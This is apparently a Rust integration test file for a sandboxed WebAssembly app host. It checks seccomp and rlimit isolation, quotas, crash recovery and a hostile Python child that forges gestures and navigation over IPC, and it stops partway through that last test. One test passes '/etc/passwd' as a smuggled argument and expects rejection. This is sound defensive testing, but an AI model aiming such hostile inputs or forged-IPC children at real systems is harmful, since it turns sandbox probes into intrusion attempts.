#![cfg(all(
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]

use std::{
    env, fs,
    io::{ErrorKind, Write},
    process::{Command, Stdio},
    thread,
    time::{Duration, Instant},
};
use wasos_protocol::{
    AbiError, AbiEvent, AbiEventKind, AbiLimits, AbiNavRequest, AppRoute, ColorRgba, NavMode, Rect,
    VerifiedOrigin,
};
use wasos_worker::{ABI_CPU_LIMIT_SECS, AS_LIMIT_BYTES};

fn parse_libtest_exact_one(name: &str, stdout: &str) -> Result<(), String> {
    let expected_line = format!("test {name} ... ok");
    let has_test_ok = stdout.lines().any(|line| line.trim() == expected_line);
    let summary = stdout
        .lines()
        .find_map(|line| line.trim().strip_prefix("test result: ok. "))
        .ok_or_else(|| format!("falta resumen 'test result: ok.' para '{name}'"))?;
    let mut parts = summary.split(';').map(str::trim);
    let passed = parts
        .next()
        .and_then(|p| p.strip_suffix(" passed"))
        .and_then(|n| n.parse::<usize>().ok());
    let failed = parts
        .next()
        .and_then(|p| p.strip_suffix(" failed"))
        .and_then(|n| n.parse::<usize>().ok());
    let ignored = parts
        .next()
        .and_then(|p| p.strip_suffix(" ignored"))
        .and_then(|n| n.parse::<usize>().ok());
    let measured = parts
        .next()
        .and_then(|p| p.strip_suffix(" measured"))
        .and_then(|n| n.parse::<usize>().ok());
    if (passed, failed, ignored, measured) != (Some(1), Some(0), Some(0), Some(0)) || !has_test_ok {
        return Err(format!(
            "ejecución supervisada inválida para '{name}': summary='{summary}', exact_ok={has_test_ok}"
        ));
    }
    Ok(())
}

fn run_supervised(name: &str, test: impl FnOnce()) -> Result<(), String> {
    if env::var_os("WASOS_IS01_CHILD").is_none() {
        let mut cmd = Command::new("timeout");
        cmd.args(["--signal=KILL", "15s"])
            .arg(env::current_exe().unwrap())
            .args(["--exact", name, "--test-threads=1"])
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        if env::args().any(|a| a == "--nocapture") {
            cmd.arg("--nocapture");
        }
        let output = cmd
            .env("WASOS_IS01_CHILD", "1")
            .output()
            .map_err(|err| format!("no se pudo lanzar supervisor para '{name}': {err}"))?;
        let stdout = String::from_utf8_lossy(&output.stdout);
        let stderr = String::from_utf8_lossy(&output.stderr);
        if env::args().any(|a| a == "--nocapture") {
            let _ = std::io::stdout().write_all(&output.stdout);
            let _ = std::io::stderr().write_all(&output.stderr);
        }
        if !output.status.success() {
            return Err(format!(
                "supervisor falló para '{name}': {}\nstdout:\n{stdout}\nstderr:\n{stderr}",
                output.status
            ));
        }
        return parse_libtest_exact_one(name, &stdout)
            .map_err(|err| format!("{err}\nstdout:\n{stdout}\nstderr:\n{stderr}"));
    }
    test();
    Ok(())
}

fn supervised(name: &str, test: impl FnOnce()) {
    if let Err(err) = run_supervised(name, test) {
        panic!("{err}");
    }
}

#[test]
fn supervised_rejects_nonexistent_test_name() {
    let err = run_supervised("__wasos_nonexistent_supervised_test__", || {
        panic!("no debe ejecutarse en el padre");
    })
    .unwrap_err();
    assert!(
        err.contains("ejecución supervisada inválida"),
        "error inesperado ante nombre inexistente: {err}"
    );
    assert!(parse_libtest_exact_one("t", "test t ... ok\ntest result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out").is_ok());
    assert!(
        parse_libtest_exact_one(
            "t",
            "test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 10 filtered out"
        )
        .is_err()
    );
    assert!(parse_libtest_exact_one("t", "test t ... ignored\ntest result: ok. 0 passed; 0 failed; 1 ignored; 0 measured; 0 filtered out").is_err());
    assert!(parse_libtest_exact_one("t", "test t ... ok").is_err());
}

fn live_children() -> Vec<u32> {
    let mut children = Vec::new();
    for entry in fs::read_dir("/proc/self/task").unwrap() {
        let path = entry.unwrap().path().join("children");
        let text = match fs::read_to_string(path) {
            Ok(text) => text,
            Err(err) if err.kind() == ErrorKind::NotFound => continue,
            Err(err) => panic!("{err}"),
        };
        for pid in text.split_whitespace() {
            children.push(pid.parse().unwrap());
        }
    }
    children
}

fn wait_no_pid(pid: u32) {
    let deadline = Instant::now() + Duration::from_secs(2);
    while live_children().contains(&pid) {
        assert!(
            Instant::now() < deadline,
            "el proceso hijo {pid} siguió vivo"
        );
        thread::sleep(Duration::from_millis(5));
    }
}

fn status_field<'a>(status: &'a str, key: &str) -> Option<&'a str> {
    status
        .lines()
        .find_map(|line| line.strip_prefix(key).map(str::trim))
}

fn seccomp_filter_count(status: &str) -> Option<u32> {
    status_field(status, "Seccomp_filters:")?.parse().ok()
}

fn verify_seccomp_inheritance(parent_filters: u32, child_status: &str) -> Result<(), String> {
    if status_field(child_status, "NoNewPrivs:") != Some("1") {
        return Err("NoNewPrivs != 1".to_owned());
    }
    if status_field(child_status, "Seccomp:") != Some("2") {
        return Err("Seccomp != 2".to_owned());
    }
    let child_filters = seccomp_filter_count(child_status)
        .ok_or_else(|| "falta Seccomp_filters en /proc/<pid>/status".to_owned())?;
    let expected = parent_filters + 1;
    if child_filters != expected {
        return Err(format!(
            "Seccomp_filters={child_filters}, esperaba {expected} (padre={parent_filters})"
        ));
    }
    Ok(())
}

fn parse_limit(limits: &str, label: &str) -> Option<(u64, u64)> {
    let rest = limits.lines().find_map(|line| line.strip_prefix(label))?;
    let mut parts = rest.split_whitespace();
    let soft = parts.next()?.parse().ok()?;
    let hard = parts.next()?.parse().ok()?;
    Some((soft, hard))
}

fn interactive_wasm() -> Vec<u8> {
    wat::parse_str(
        r#"(module
            (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))
            (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
            (import "wasos_v0" "time_now_ms" (func $now (result i64)))
            (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
            (import "wasos_v0" "nav_request" (func $nav (param i32 i32 i32) (result i32)))

            (memory (export "memory") 2)
            ;; 0..4096: RGBA framebuffer (hasta 16x16 = 1024 bytes)
            ;; 4096: evento AbiEvent (16 bytes)
            ;; 4200: "tick"
            ;; 4216: "key"
            ;; 4232: "/next"
            (data (i32.const 4200) "tick")
            (data (i32.const 4216) "key")
            (data (i32.const 4232) "/next")

            (global $w (mut i32) (i32.const 4))
            (global $h (mut i32) (i32.const 4))
            (global $color (mut i32) (i32.const 0xff336699))

            (func (export "wasos_init") (param $w i32) (param $h i32)
                local.get $w
                global.set $w
                local.get $h
                global.set $h
            )

            (func (export "wasos_frame") (param $dt i32)
                (local $kind i32)
                (local $i i32)
                (local $total i32)
                ;; Registrar tiempo monotónico sin fallar
                call $now
                drop
                ;; Emitir log "tick"
                i32.const 4200
                i32.const 4
                call $log
                drop

                (loop $drain
                    i32.const 4096
                    call $poll
                    i32.const 1
                    i32.eq
                    if
                        i32.const 4096
                        i32.load
                        local.set $kind
                        ;; KeyDown (1): cambia color al payload y loguea "key"
                        local.get $kind
                        i32.const 1
                        i32.eq
                        if
                            i32.const 4100
                            i32.load
                            global.set $color
                            i32.const 4216
                            i32.const 3
                            call $log
                            drop
                        end
                        ;; MouseDown (4): solicita navegación relativa "/next"
                        local.get $kind
                        i32.const 4
                        i32.eq
                        if
                            i32.const 4232
                            i32.const 5
                            i32.const 0
                            call $nav
                            drop
                        end
                        br $drain
                    end
                )

                ;; Pintar superficie RGBA con $color
                global.get $w
                global.get $h
                i32.mul
                i32.const 4
                i32.mul
                local.set $total
                i32.const 0
                local.set $i
                (loop $fill
                    local.get $i
                    local.get $total
                    i32.lt_u
                    if
                        local.get $i
                        global.get $color
                        i32.store
                        local.get $i
                        i32.const 4
                        i32.add
                        local.set $i
                        br $fill
                    end
                )

                i32.const 0
                global.get $w
                global.get $h
                call $present
                drop
            )
        )"#,
    )
    .unwrap()
}

fn loop_wasm() -> Vec<u8> {
    wat::parse_str(
        r#"(module
            (memory (export "memory") 1)
            (func (export "wasos_init") (param i32 i32))
            (func (export "wasos_frame") (param i32)
                (loop $inf br $inf)
            )
        )"#,
    )
    .unwrap()
}

fn forbidden_import_wasm() -> Vec<u8> {
    wat::parse_str(
        r#"(module
            (import "wasi_snapshot_preview1" "fd_write" (func (param i32 i32 i32 i32) (result i32)))
            (memory (export "memory") 1)
            (func (export "wasos_init") (param i32 i32))
            (func (export "wasos_frame") (param i32))
        )"#,
    )
    .unwrap()
}

#[test]
fn abi_process_interactive_and_isolation() {
    supervised("abi_process_interactive_and_isolation", || {
        assert!(live_children().is_empty());
        let host = wasos_app::boot().unwrap();
        assert!(host.remove_abi());
        assert!(!host.provider_ids().contains(&15));
        host.install_abi_process().unwrap();
        assert!(host.provider_ids().contains(&20));
        assert!(host.install_abi_process().is_err());

        let bytes = interactive_wasm();
        let tab_a = host
            .open_tab(VerifiedOrigin::https("a.wasos.example", None).unwrap())
            .unwrap();
        let s_a = host.tab_session(tab_a).unwrap();
        let surf_a = host
            .create_tab_surface(tab_a, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let inst_a = host.spawn_abi_app(s_a, &bytes, 4, 4).unwrap();

        let tab_b = host
            .open_tab(VerifiedOrigin::https("b.wasos.example", None).unwrap())
            .unwrap();
        let s_b = host.tab_session(tab_b).unwrap();
        let surf_b = host
            .create_tab_surface(tab_b, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let inst_b = host.spawn_abi_app(s_b, &bytes, 4, 4).unwrap();

        let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();
        let pid_b = host.abi_child_pid(s_b, inst_b).unwrap().unwrap();
        let parent_pid = std::process::id();
        assert_ne!(pid_a, parent_pid);
        assert_ne!(pid_b, parent_pid);
        assert_ne!(pid_a, pid_b);

        let parent_status = fs::read_to_string("/proc/self/status").unwrap();
        let parent_filters = seccomp_filter_count(&parent_status).unwrap();
        for pid in [pid_a, pid_b] {
            let status_text = fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
            verify_seccomp_inheritance(parent_filters, &status_text).unwrap();

            let limits_text = fs::read_to_string(format!("/proc/{pid}/limits")).unwrap();
            assert_eq!(
                parse_limit(&limits_text, "Max cpu time"),
                Some((ABI_CPU_LIMIT_SECS, ABI_CPU_LIMIT_SECS))
            );
            assert_eq!(
                parse_limit(&limits_text, "Max address space"),
                Some((AS_LIMIT_BYTES, AS_LIMIT_BYTES))
            );
            assert_eq!(parse_limit(&limits_text, "Max file size"), Some((0, 0)));
            assert_eq!(
                parse_limit(&limits_text, "Max core file size"),
                Some((0, 0))
            );
            let (nofile_soft, nofile_hard) = parse_limit(&limits_text, "Max open files").unwrap();
            assert!(nofile_soft > 0 && nofile_soft <= 16 && nofile_hard <= 16);
        }

        let new_color_u32 = 0xff11_22ee_u32;
        host.activate_tab(tab_a).unwrap();
        let rep_a = host
            .step_interactive_session_with_events(
                s_a,
                inst_a,
                surf_a,
                16,
                100,
                &[
                    AbiEvent {
                        kind: AbiEventKind::KeyDown,
                        a: new_color_u32,
                        b: 0,
                        c: 0,
                    },
                    AbiEvent {
                        kind: AbiEventKind::MouseDown,
                        a: 1,
                        b: 1,
                        c: 0,
                    },
                ],
            )
            .unwrap();
        assert_eq!(rep_a.events_consumed, 2);
        assert_eq!(rep_a.logs, vec!["tick", "key"]);
        assert_eq!(
            rep_a.nav_request,
            Some(AbiNavRequest::SameOrigin {
                route: AppRoute::parse("/next").unwrap(),
                mode: NavMode::Push,
            })
        );
        let [r, g, b, a] = new_color_u32.to_le_bytes();
        assert_eq!(
            host.surface_pixel(s_a, surf_a, 1, 1),
            Ok(Some(ColorRgba::new(r, g, b, a)))
        );

        let rep_b = host
            .step_interactive_session(s_b, inst_b, surf_b, 16, 116)
            .unwrap();
        assert_eq!(rep_b.events_consumed, 0);
        assert_eq!(rep_b.logs, vec!["tick"]);
        assert_eq!(rep_b.nav_request, None);
        let [br, bg, bb, ba] = 0xff33_6699_u32.to_le_bytes();
        assert_eq!(
            host.surface_pixel(s_b, surf_b, 1, 1),
            Ok(Some(ColorRgba::new(br, bg, bb, ba)))
        );

        assert_eq!(host.close_tab(tab_a), Ok(true));
        assert_eq!(host.abi_session_instances(s_a), Ok(0));
        assert_eq!(
            host.abi_stats(),
            Ok(wasos_app::AbiStats {
                active_instances: 1
            })
        );
        wait_no_pid(pid_a);
        assert!(live_children().contains(&pid_b));

        assert_eq!(host.close_tab(tab_b), Ok(true));
        wait_no_pid(pid_b);
        host.shutdown();
        assert!(live_children().is_empty());
    });
}

#[test]
fn abi_process_crash_quota_and_recovery_attack() {
    supervised("abi_process_crash_quota_and_recovery_attack", || {
        assert!(live_children().is_empty());

        let extra_arg = Command::new(env!("CARGO_BIN_EXE_wasos-app"))
            .args(["--abi-child", "/etc/passwd"])
            .output()
            .unwrap();
        assert!(!extra_arg.status.success());

        // Trama IPC gigante hacia el hijo debe rechazarse sin colgar ni crear procesos huérfanos
        let mut child = Command::new(env!("CARGO_BIN_EXE_wasos-app"))
            .arg("--abi-child")
            .env_clear()
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        {
            let mut stdin = child.stdin.take().unwrap();
            let _ = stdin.write_all(&[1u8]);
            let _ = stdin.write_all(&u32::MAX.to_le_bytes());
        }
        let status = child.wait().unwrap();
        assert!(!status.success());
        assert!(live_children().is_empty());

        let host = wasos_app::boot().unwrap();
        assert!(host.remove_abi());
        let limits = AbiLimits::new(2, 2 * 1024 * 1024, 500_000, 50_000, 64, 64, 256, 8).unwrap();
        host.install_abi_process_with_limits(limits).unwrap();

        let bytes = interactive_wasm();
        let tab_a = host
            .open_tab(VerifiedOrigin::https("safe.wasos.example", None).unwrap())
            .unwrap();
        let s_a = host.tab_session(tab_a).unwrap();
        let surf_a = host
            .create_tab_surface(tab_a, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let inst_a = host.spawn_abi_app(s_a, &bytes, 4, 4).unwrap();

        let tab_b = host
            .open_tab(VerifiedOrigin::https("victim.wasos.example", None).unwrap())
            .unwrap();
        let s_b = host.tab_session(tab_b).unwrap();
        let surf_b = host
            .create_tab_surface(tab_b, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let inst_b = host.spawn_abi_app(s_b, &bytes, 4, 4).unwrap();

        // Exceso de cuota de instancias
        assert_eq!(
            host.spawn_abi_app(s_b, &bytes, 4, 4),
            Err(AbiError::InstanceLimitExceeded)
        );

        // Suplantación de propietario sobre inst_b
        assert_eq!(
            host.step_abi_app(s_a, inst_b, 16, 100, vec![]),
            Err(AbiError::WrongOwner)
        );
        assert_eq!(host.destroy_abi_app(s_a, inst_b), Err(AbiError::WrongOwner));
        assert_eq!(host.abi_child_pid(s_a, inst_b), Ok(None));

        // Matar con SIGKILL el proceso hijo de inst_b
        let pid_b = host.abi_child_pid(s_b, inst_b).unwrap().unwrap();
        let kill_status = Command::new("kill")
            .args(["-KILL", &pid_b.to_string()])
            .status()
            .unwrap();
        assert!(kill_status.success());

        // Al avanzar inst_b, detecta crash, recoge el PID y libera la cuota
        assert_eq!(
            host.step_interactive_session(s_b, inst_b, surf_b, 16, 120),
            Err(AbiError::ExecutionFailed)
        );
        wait_no_pid(pid_b);
        assert_eq!(host.abi_session_instances(s_b), Ok(0));
        assert_eq!(
            host.abi_stats(),
            Ok(wasos_app::AbiStats {
                active_instances: 1
            })
        );

        // La pestaña sana A sigue progresando intacta
        let rep_a = host
            .step_interactive_session(s_a, inst_a, surf_a, 16, 136)
            .unwrap();
        assert_eq!(rep_a.logs, vec!["tick"]);

        // Import prohibido y módulo inválido son rechazados sin consumir cuota
        assert_eq!(
            host.spawn_abi_app(s_b, &forbidden_import_wasm(), 4, 4),
            Err(AbiError::ForbiddenImport)
        );
        assert_eq!(
            host.spawn_abi_app(s_b, b"not-wasm", 4, 4),
            Err(AbiError::InvalidModule)
        );

        // Recuperación: inst_c reutiliza la cuota liberada con un nuevo PID
        let inst_c = host.spawn_abi_app(s_b, &loop_wasm(), 4, 4).unwrap();
        let pid_c = host.abi_child_pid(s_b, inst_c).unwrap().unwrap();
        assert_ne!(pid_c, pid_b);
        assert_eq!(
            host.step_interactive_session(s_b, inst_c, surf_b, 16, 152),
            Err(AbiError::Timeout)
        );
        assert_eq!(host.destroy_abi_app(s_b, inst_c), Ok(()));
        wait_no_pid(pid_c);

        // La pestaña sana A sigue viva hasta el apagado
        assert!(
            host.step_interactive_session(s_a, inst_a, surf_a, 16, 168)
                .is_ok()
        );
        host.shutdown();
        assert!(live_children().is_empty());
    });
}

#[test]
fn idle_process_instance_scope() {
    supervised("idle_process_instance_scope", || {
        let host = wasos_app::boot().unwrap();
        assert!(host.remove_abi());
        host.install_abi_process().unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::local("idle.wasm").unwrap())
            .unwrap();
        let session = host.tab_session(tab).unwrap();
        for marker in [true, false] {
            let export = if marker {
                r#"(func (export "wasos_on_demand") unreachable)"#
            } else {
                ""
            };
            let bytes = wat::parse_str(format!(
                r#"(module (memory (export "memory") 1)
                {export} (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)))"#
            ))
            .unwrap();
            let id = host.spawn_abi_app(session, &bytes, 4, 4).unwrap();
            let report = host.step_abi_app(session, id, 16, 0, vec![]).unwrap();
            assert_eq!(report.on_demand, marker);
            host.destroy_abi_app(session, id).unwrap();
        }
        assert!(live_children().is_empty());
    });
}

#[cfg(all(feature = "fs", feature = "nav"))]
fn shared_activation_wasm() -> Vec<u8> {
    wat::parse_str(
        r#"(module
            (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
            (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
            (import "wasos_v0" "nav_request" (func $nav (param i32 i32 i32) (result i32)))
            (import "wasos_v0" "fs_pick_open" (func $fs_pick_open (param i32) (result i64)))
            (import "wasos_v0" "clipboard_read" (func $clip_read (param i32 i32) (result i32)))
            (import "wasos_v0" "clipboard_write" (func $clip_write (param i32 i32) (result i32)))

            (memory (export "memory") 1)
            (data (i32.const 1024) "/destino")
            (data (i32.const 1040) "nuevo")

            (func $log_i32 (param $v i32)
                (local $neg i32)
                (local $n i32)
                (local $pos i32)
                (local.set $pos (i32.const 2080))
                (if (i32.lt_s (local.get $v) (i32.const 0))
                    (then
                        (local.set $neg (i32.const 1))
                        (local.set $n (i32.sub (i32.const 0) (local.get $v)))
                    )
                    (else
                        (local.set $n (local.get $v))
                    )
                )
                (if (i32.eqz (local.get $n))
                    (then
                        (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                        (i32.store8 (local.get $pos) (i32.const 48))
                    )
                    (else
                        (block $done
                            (loop $lp
                                (br_if $done (i32.eqz (local.get $n)))
                                (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10))))
                                (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                                (br $lp)
                            )
                        )
                    )
                )
                (if (local.get $neg)
                    (then
                        (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                        (i32.store8 (local.get $pos) (i32.const 45))
                    )
                )
                (drop (call $log (local.get $pos) (i32.sub (i32.const 2080) (local.get $pos))))
            )

            (func (export "wasos_init") (param i32 i32))

            (func (export "wasos_frame") (param $dt i32)
                ;; Drenar todos los eventos de entrada (incluyendo KeyDown + MouseDown)
                (loop $drain
                    i32.const 0
                    call $poll
                    i32.const 1
                    i32.eq
                    if
                        br $drain
                    end
                )
                ;; dt=1: fs_pick_open -> clipboard_read -> clipboard_write -> nav_request
                (if (i32.eq (local.get $dt) (i32.const 1))
                    (then
                        (call $log_i32 (i32.wrap_i64 (call $fs_pick_open (i32.const 0))))
                        (call $log_i32 (call $clip_read (i32.const 512) (i32.const 64)))
                        (call $log_i32 (call $clip_write (i32.const 1040) (i32.const 5)))
                        (call $log_i32 (call $nav (i32.const 1024) (i32.const 8) (i32.const 0)))
                    )
                )
                ;; dt=2: clipboard_write -> fs_pick_open -> nav_request
                (if (i32.eq (local.get $dt) (i32.const 2))
                    (then
                        (call $log_i32 (call $clip_write (i32.const 1040) (i32.const 5)))
                        (call $log_i32 (i32.wrap_i64 (call $fs_pick_open (i32.const 0))))
                        (call $log_i32 (call $nav (i32.const 1024) (i32.const 8) (i32.const 0)))
                    )
                )
                ;; dt=3: nav_request -> fs_pick_open -> clipboard_read
                (if (i32.eq (local.get $dt) (i32.const 3))
                    (then
                        (call $log_i32 (call $nav (i32.const 1024) (i32.const 8) (i32.const 0)))
                        (call $log_i32 (i32.wrap_i64 (call $fs_pick_open (i32.const 0))))
                        (call $log_i32 (call $clip_read (i32.const 512) (i32.const 64)))
                    )
                )
                ;; dt=4: intentar reutilizar turno previo sin nuevos eventos
                (if (i32.eq (local.get $dt) (i32.const 4))
                    (then
                        (call $log_i32 (call $nav (i32.const 1024) (i32.const 8) (i32.const 0)))
                        (call $log_i32 (i32.wrap_i64 (call $fs_pick_open (i32.const 0))))
                        (call $log_i32 (call $clip_read (i32.const 512) (i32.const 64)))
                    )
                )
            )
        )"#,
    )
    .unwrap()
}

#[cfg(all(feature = "fs", feature = "nav"))]
#[test]
fn abi_parent_activation_once() {
    supervised("abi_parent_activation_once", || {
        let dir = std::env::temp_dir().join(format!("wasos-ipc04-once-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("doc.txt"), b"contenido").unwrap();

        let host = wasos_app::boot().unwrap();
        let origin = VerifiedOrigin::https("once.wasos.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let session = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        host.activate_tab(tab).unwrap();
        host.host_navigate(session, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        host.host_set_clipboard("inicial").unwrap();

        let wasm = shared_activation_wasm();
        let inst = host.spawn_abi_app(session, &wasm, 4, 4).unwrap();
        let both_gestures = vec![
            AbiEvent {
                kind: AbiEventKind::KeyDown,
                a: b'x' as u32,
                b: 0,
                c: 0,
            },
            AbiEvent {
                kind: AbiEventKind::MouseDown,
                a: 1,
                b: 1,
                c: 0,
            },
        ];

        // Turno 1: fs_pick_open consume la única activación; clipboard y nav se deniegan.
        host.queue_picked_file(session, &dir, "doc.txt", wasos_protocol::FileRights::Read)
            .unwrap();
        let r1 = host
            .step_interactive_session_with_events(session, inst, surf, 1, 10, &both_gestures)
            .unwrap();
        assert_eq!(r1.logs, vec!["1", "-9", "-9", "-4"]);
        assert_eq!(r1.nav_request, None);
        assert_eq!(host.fs_stats().unwrap().active_grants, 1);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("inicial")
        );

        // Turno 2: clipboard_write consume la única activación; fs y nav se deniegan.
        host.queue_picked_file(session, &dir, "doc.txt", wasos_protocol::FileRights::Read)
            .unwrap();
        let r2 = host
            .step_interactive_session_with_events(session, inst, surf, 2, 20, &both_gestures)
            .unwrap();
        assert_eq!(r2.logs, vec!["5", "-9", "-4"]);
        assert_eq!(r2.nav_request, None);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("nuevo")
        );
        assert_eq!(host.pending_picked_files(session), 1);

        // Turno 3: nav_request consume la única activación; fs y clipboard se deniegan.
        let r3 = host
            .step_interactive_session_with_events(session, inst, surf, 3, 30, &both_gestures)
            .unwrap();
        assert_eq!(r3.logs, vec!["1", "-9", "-9"]);
        assert_eq!(
            r3.nav_request,
            Some(AbiNavRequest::SameOrigin {
                route: AppRoute::parse("/destino").unwrap(),
                mode: NavMode::Push,
            })
        );
        assert_eq!(host.pending_picked_files(session), 1);

        // Turno con proveedor de proceso (ID 20): un efecto con foco + MouseDown, cero en el siguiente.
        assert!(host.remove_abi());
        host.install_abi_process().unwrap();
        let proc_inst = host
            .spawn_abi_app(session, &interactive_wasm(), 4, 4)
            .unwrap();
        let rp1 = host
            .step_interactive_session_with_events(
                session,
                proc_inst,
                surf,
                16,
                40,
                &[AbiEvent {
                    kind: AbiEventKind::MouseDown,
                    a: 1,
                    b: 1,
                    c: 0,
                }],
            )
            .unwrap();
        assert_eq!(
            rp1.nav_request,
            Some(AbiNavRequest::SameOrigin {
                route: AppRoute::parse("/next").unwrap(),
                mode: NavMode::Push,
            })
        );
        let rp2 = host
            .step_interactive_session(session, proc_inst, surf, 16, 56)
            .unwrap();
        assert_eq!(rp2.nav_request, None);

        host.destroy_abi_app(session, proc_inst).unwrap();
        host.shutdown();
        let _ = fs::remove_dir_all(&dir);
        assert!(live_children().is_empty());
    });
}

#[cfg(all(feature = "fs", feature = "nav"))]
#[test]
fn abi_child_forged_gesture_attack() {
    supervised("abi_child_forged_gesture_attack", || {
        use std::cell::RefCell;
        use wasos_protocol::SessionId;
        use wasos_worker::{
            ProcessAbiManager,
            abi_ipc::{
                AbiBridgeOutcome, AbiRpcDispatcher, AbiTurnActivation, OP_BRIDGE_ACTIVATION_PROBE,
            },
        };

        // Parte A: hijo hostil Python hablando RPC v1 intentando inventar gesto,
        // reutilizar turno o actuar tras perder foco.
        struct ProbeDispatcher<'a> {
            activation: &'a RefCell<AbiTurnActivation>,
            statuses: Vec<String>,
        }
        impl AbiRpcDispatcher for ProbeDispatcher<'_> {
            fn dispatch(&mut self, owner: SessionId, op: u16, payload: &[u8]) -> AbiBridgeOutcome {
                assert_eq!(op, OP_BRIDGE_ACTIVATION_PROBE);
                assert!(payload.is_empty());
                if self.activation.borrow_mut().consume(owner) {
                    self.statuses.push("ok".to_owned());
                    AbiBridgeOutcome::Ok(vec![1])
                } else {
                    self.statuses.push("denied".to_owned());
                    AbiBridgeOutcome::Denied
                }
            }
        }

        let script = r#"
import struct, sys
HDR = struct.Struct('<HBBHHQI')
def read_exact(n):
    buf = bytearray()
    while len(buf) < n:
        chunk = sys.stdin.buffer.read(n - len(buf))
        if not chunk:
            return None
        buf.extend(chunk)
    return bytes(buf)
def read_frame():
    raw = read_exact(HDR.size)
    if raw is None:
        return None
    ver, cls, kind, op, flags, corr, plen = HDR.unpack(raw)
    payload = read_exact(plen) if plen else b''
    return (kind, op, corr, payload)
def write_frame(kind, op, corr, payload=b''):
    sys.stdout.buffer.write(HDR.pack(1, 1, kind, op, 0, corr, len(payload)))
    if payload:
        sys.stdout.buffer.write(payload)
    sys.stdout.buffer.flush()
def forged_nav_report():
    nav = b'/forged'
    # events_consumed=0, gpu_submitted=0, presented=None(0), logs=0, nav=SameOrigin(1), Push(0), len, nav, pointer_capture=None(0)
    return struct.pack('<IBBI', 0, 0, 0, 0) + b'\x01\x00' + struct.pack('<I', len(nav)) + nav + b'\x00'

bcorr = 100
while True:
    frame = read_frame()
    if frame is None:
        break
    kind, op, corr, payload = frame
    if op == 1: # OP_SPAWN
        write_frame(2, 1, corr, struct.pack('<BI', 0, 0))
    elif op == 2: # OP_STEP
        dt = struct.unpack_from('<I', payload, 0)[0]
        # dt == 2 intenta 2 probes en el mismo turno; el resto intenta 1 probe.
        probes = 2 if dt == 2 else 1
        for _ in range(probes):
            bcorr += 1
            write_frame(3, 0x0102, bcorr, b'')
            rep = read_frame()
            assert rep is not None and rep[0] == 4
        # Siempre intenta devolver nav_request falsificado
        write_frame(2, 2, corr, forged_nav_report())
    elif op == 3: # OP_DESTROY
        write_frame(2, 3, corr)
        break
"#;
        let minimal_wasm = wat::parse_str(
            r#"(module (memory (export "memory") 1)
            (func (export "wasos_init") (param i32 i32))
            (func (export "wasos_frame") (param i32)))"#,
        )
        .unwrap();
        let owner = SessionId(42);
        let mut mgr = ProcessAbiManager::new("/usr/bin/python3", ["-u", "-c", script]);
        let inst_py = mgr.spawn(owner, &minimal_wasm, 4, 4).unwrap();
        let activation = RefCell::new(AbiTurnActivation::new());
        let mouse_down = vec![AbiEvent {
            kind: AbiEventKind::MouseDown,
            a: 1,
            b: 1,
            c: 0,
        }];
        let mouse_move = vec![AbiEvent {
            kind: AbiEventKind::MouseMove,
            a: 2,
            b: 2,
            c: 0,
        }];

        // 1. Inventa gesto: sin eventos y con solo MouseMove -> DENIED y nav_request=None
        let mut d = ProbeDispatcher {
            activation: &activation,
            statuses: Vec::new(),
        };
        activation.borrow_mut().arm(owner, true, &[]);
        let r0 = mgr
            .step_frame_with_dispatcher(owner, inst_py, 1, 10, vec![], Some(&mut d))
            .unwrap();
        activation.borrow_mut().clear();
        assert_eq!(d.statuses, vec!["denied"]);
        assert_eq!(r0.nav_request, None);

        d.statuses.clear();
        activation.borrow_mut().arm(owner, true, &mouse_move);
        let r1 = mgr
            .step_frame_with_dispatcher(owner, inst_py, 1, 20, mouse_move, Some(&mut d))
            .unwrap();
        activation.borrow_mut().clear();
        assert_eq!(d.statuses, vec!["denied"]);
        assert_eq!(r1.nav_request, None);

        // 2. Reutiliza turno: con foco + MouseDown solo el primer probe obtiene OK;
        //    el segundo probe y el nav_request falsificado se niegan.
        d.statuses.clear();
        activation.borrow_mut().arm(owner, true, &mouse_down);
        let mut r2 = mgr
            .step_frame_with_dispatcher(owner, inst_py, 2, 30, mouse_down.clone(), Some(&mut d))
            .unwrap();
        if r2.nav_request.is_some() && !activation.borrow_mut().consume(owner) {
            r2.nav_request = None;
        }
        activation.borrow_mut().clear();
        assert_eq!(d.statuses, vec!["ok", "denied"]);
        assert_eq!(r2.nav_request, None);

        // Turno siguiente sin gesto intentando reutilizar el anterior -> DENIED y None.
        d.statuses.clear();
        activation.borrow_mut().arm(owner, true, &[]);
        let mut r3 = mgr
            .step_frame_with_dispatcher(owner, inst_py, 1, 40, vec![], Some(&mut d))
            .unwrap();
        if r3.nav_request.is_some() && !activation.borrow_mut().consume(owner) {
            r3.nav_request = None;
        }
        activation.borrow_mut().clear();
